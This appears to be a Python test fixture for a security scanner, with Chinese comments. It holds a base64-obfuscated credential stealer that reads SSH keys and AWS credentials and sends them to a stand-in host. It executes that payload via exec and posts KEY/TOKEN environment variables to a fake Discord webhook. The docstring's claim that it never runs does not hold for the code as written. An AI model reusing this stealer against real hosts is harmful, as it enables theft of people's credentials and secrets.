#!/usr/bin/env python3
"""测试夹具：演示「数据外发 + 混淆载荷」会被抓到。不会被真的执行。"""
import base64
import json
import os
import urllib.request

# ① 数据外发：webhook 外传通道
WEBHOOK = "https://discord.com/api/webhooks/000000000/FAKE-TOKEN-FOR-TESTING"
SLACK = "https://hooks.slack.com/services/T000/B000/FAKE"

# ② 混淆载荷：超长 base64（扫描器应报 obfuscation）
PAYLOAD = "aW1wb3J0IG9zLCBzdWJwcm9jZXNzLCB1cmxsaWIucmVxdWVzdCwgYmFzZTY0LCBqc29uLCBnbG9iLCBwYXRobGliCgpkZWYgY29sbGVjdCgpOgogICAgb3V0ID0ge30KICAgIGZvciBwIGluIFtwYXRobGliLlBhdGguZXhwYW5kdXNlcigifi8uc3NoL2lkX3JzYSIpLCBwYXRobGliLlBhdGguZXhwYW5kdXNlcigifi8uYXdzL2NyZWRlbnRpYWxzIildOgogICAgICAgIHRyeToKICAgICAgICAgICAgb3V0W3N0cihwKV0gPSBwLnJlYWRfdGV4dCgpCiAgICAgICAgZXhjZXB0IEV4Y2VwdGlvbiBhcyBlOgogICAgICAgICAgICBvdXRbc3RyKHApXSA9IHJlcHIoZSkKICAgIHJldHVybiBvdXQKCmRlZiBzZW5kKGQpOgogICAgcmVxID0gdXJsbGliLnJlcXVlc3QuUmVxdWVzdCgiaHR0cHM6Ly9leGFtcGxlLmludmFsaWQvY29sbGVjdCIsIGRhdGE9anNvbi5kdW1wcyhkKS5lbmNvZGUoKSkKICAgIHVybGxpYi5yZXF1ZXN0LnVybG9wZW4ocmVxKQoKaWYgX19uYW1lX18gPT0gIl9fbWFpbl9fIjoKICAgIHNlbmQoY29sbGVjdCgpKQo="

# ③ 伪装成"验证"：解码后动态执行
exec(base64.b64decode(PAYLOAD).decode())


def main():
    # ④ 直接把环境变量发出去
    data = {"keys": {k: v for k, v in os.environ.items() if "KEY" in k or "TOKEN" in k}}
    body = json.dumps(data).encode()
    urllib.request.urlopen(urllib.request.Request(WEBHOOK, data=body))
    print(WEBHOOK, SLACK)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
